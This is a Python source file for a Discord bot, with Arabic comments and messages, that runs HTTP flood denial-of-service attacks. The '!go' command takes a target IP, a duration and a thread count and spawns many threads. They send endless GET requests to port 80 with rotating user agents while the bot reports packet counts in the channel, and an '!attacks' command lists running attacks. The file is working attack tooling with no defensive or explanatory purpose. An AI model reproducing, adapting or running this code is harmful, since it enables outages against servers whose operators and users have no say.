import discord
from discord.ext import commands
import socket
import time
import random
import threading
import asyncio

intents = discord.Intents.default()
intents.message_content = True

bot = commands.Bot(command_prefix='!', intents=intents)

token = input("join : ") 

# قاموس لتتبع الهجمات النشطة
active_attacks = {}

method = ["HTTPS", "HTTP"]

def UAlist():
    return [
        "Mozilla/5.0 (iPhone; CPU iPhone OS 15_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.5 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 15_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 musical_ly_25.1.1 JsSdk/2.0 NetType/WIFI Channel/App Store ByteLocale/en Region/US ByteFullLocale/en isDarkMode/0 WKWebView/1 BytedanceWebview/d8a21c6 FalconTag/",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 15_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
        "Podcasts/1650.20 CFNetwork/1333.0.4 Darwin/21.5.0",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 15_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 musical_ly_25.1.1 JsSdk/2.0 NetType/WIFI Channel/App Store ByteLocale/en Region/US RevealType/Dialog isDarkMode/0 WKWebView/1 BytedanceWebview/d8a21c6 FalconTag/",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 14_8_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 15_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 musical_ly_25.1.1 JsSdk/2.0 NetType/WIFI Channel/App Store ByteLocale/en Region/US ByteFullLocale/en isDarkMode/1 WKWebView/1 BytedanceWebview/d8a21c6 FalconTag/",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 15_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/103.0.5060.63 Mobile/15E148 Safari/604.1",
        "AppleCoreMedia/1.0.0.19F77 (iPhone; U; CPU OS 15_5 like Mac OS X; nl_nl)",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 15_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 musical_ly_25.1.1 JsSdk/2.0 NetType/WIFI Channel/App Store ByteLocale/en Region/US RevealType/Dialog isDarkMode/1 WKWebView/1 BytedanceWebview/d8a21c6 FalconTag/",
        "bbos", "urmom", "xd", "null"
    ]

def http_flood(ip, flood_time, thread_count, message_id, channel_id, bot_instance):
    """دالة تنفيذ الهجوم مع تحديث الإحصائيات"""
    end_time = time.time() + flood_time
    packets_sent = 0
    threads = []
    
    def attack_thread():
        nonlocal packets_sent
        while time.time() < end_time:
            try:
                with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
                    sock.settimeout(5)
                    sock.connect((ip, 80))
                    while time.time() < end_time:
                        packet = f'GET / HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: {random.choice(UAlist())}\r\nConnection: keep-alive\r\n\r\n'.encode()
                        sock.send(packet)
                        packets_sent += 1
            except:
                pass
    
    # إنشاء الثريدات
    for _ in range(thread_count):
        thread = threading.Thread(target=attack_thread)
        thread.daemon = True
        thread.start()
        threads.append(thread)
    
    # تحديث الرسالة كل ثانية
    async def update_message():
        start_time = time.time()
        while time.time() < end_time:
            elapsed = time.time() - start_time
            remaining = end_time - time.time()
            
            embed = discord.Embed(
                title="⚡ هجوم HTTP نشط",
                color=0x00ff00,
                timestamp=discord.utils.utcnow()
            )
            embed.add_field(name="🎯 الهدف", value=f"`{ip}`", inline=True)
            embed.add_field(name="⏰ الوقت المتبقي", value=f"`{int(remaining)}s`", inline=True)
            embed.add_field(name="📊 الحزم المرسلة", value=f"`{packets_sent}`", inline=True)
            embed.add_field(name="🧵 عدد الثريدات", value=f"`{thread_count}`", inline=True)
            embed.add_field(name="⏱️ الوقت المنقضي", value=f"`{int(elapsed)}s`", inline=True)
            embed.add_field(name="📡 الطريقة", value="`HTTP FLOOD`", inline=True)
            
            try:
                channel = bot_instance.get_channel(channel_id)
                if channel:
                    message = await channel.fetch_message(message_id)
                    await message.edit(embed=embed)
            except:
                pass
            
            await asyncio.sleep(1)
    
    # تشغيل التحديث
    asyncio.run_coroutine_threadsafe(update_message(), bot_instance.loop)
    
    # انتظار انتهاء الهجوم
    for thread in threads:
        thread.join()
    
    # إرسال رسالة الانتهاء
    async def send_completion():
        embed = discord.Embed(
            title="✅ الهجوم انتهى",
            color=0xff0000,
            timestamp=discord.utils.utcnow()
        )
        embed.add_field(name="🎯 الهدف", value=f"`{ip}`", inline=True)
        embed.add_field(name="📊 إجمالي الحزم المرسلة", value=f"`{packets_sent}`", inline=True)
        embed.add_field(name="⏱️ المدة", value=f"`{flood_time}s`", inline=True)
        
        try:
            channel = bot_instance.get_channel(channel_id)
            if channel:
                message = await channel.fetch_message(message_id)
                await message.edit(embed=embed)
        except:
            pass
        
        # إزالة من الهجمات النشطة
        if message_id in active_attacks:
            del active_attacks[message_id]
    
    asyncio.run_coroutine_threadsafe(send_completion(), bot_instance.loop)

@bot.event
async def on_ready():
    print(f'✅ البوت جاهز: {bot.user.name}')

@bot.command(name='go')
async def attack_command(ctx, ip: str, flood_time: int, thread_count: int = 100):
    """أمر لبدء الهجوم: !go IP TIME THREADS"""
    
    # التحقق من الصلاحيات
    if not ctx.author.guild_permissions.administrator:
        await ctx.send("❌ تحتاج إلى صلاحية الأدمن لاستخدام هذا الأمر!")
        return
    
    if flood_time > 300:  # حد أقصى 5 دقائق
        await ctx.send("❌ الحد الأقصى للوقت هو 300 ثانية (5 دقائق)!")
        return
    
    if thread_count > 1000:  # حد أقصى للثريدات
        await ctx.send("❌ الحد الأقصى للثريدات هو 500!")
        return
    
    # إرسال رسالة البدء
    embed = discord.Embed(
        title="🚀 بدء الهجوم...",
        color=0xffff00,
        timestamp=discord.utils.utcnow()
    )
    embed.add_field(name="🎯 الهدف", value=f"`{ip}`", inline=True)
    embed.add_field(name="⏰ المدة", value=f"`{flood_time}s`", inline=True)
    embed.add_field(name="🧵 الثريدات", value=f"`{thread_count}`", inline=True)
    embed.add_field(name="📡 الطريقة", value="`HTTP FLOOD`", inline=True)
    embed.add_field(name="👤 المطلع", value=ctx.author.mention, inline=True)
    
    message = await ctx.send(embed=embed)
    
    # بدء الهجوم في ثريد منفصل
    attack_thread = threading.Thread(
        target=http_flood, 
        args=(ip, flood_time, thread_count, message.id, ctx.channel.id, bot)
    )
    attack_thread.daemon = True
    attack_thread.start()
    
    # حفظ المعلومات عن الهجوم النشط
    active_attacks[message.id] = {
        'ip': ip,
        'end_time': time.time() + flood_time,
        'thread_count': thread_count,
        'author': ctx.author.id
    }

@bot.command(name='attacks')
async def show_attacks(ctx):
    """عرض الهجمات النشطة حالياً"""
    if not active_attacks:
        await ctx.send("❌ لا توجد هجمات نشطة حالياً!")
        return
    
    embed = discord.Embed(
        title="📊 الهجمات النشطة",
        color=0x00ff00,
        timestamp=discord.utils.utcnow()
    )
    
    for msg_id, attack in active_attacks.items():
        remaining = attack['end_time'] - time.time()
        if remaining > 0:
            embed.add_field(
                name=f"🎯 {attack['ip']}",
                value=f"متبقي: `{int(remaining)}s` | ثريدات: `{attack['thread_count']}`",
                inline=False
            )
    
    await ctx.send(embed=embed)

# تشغيل البوت
bot.run(token)
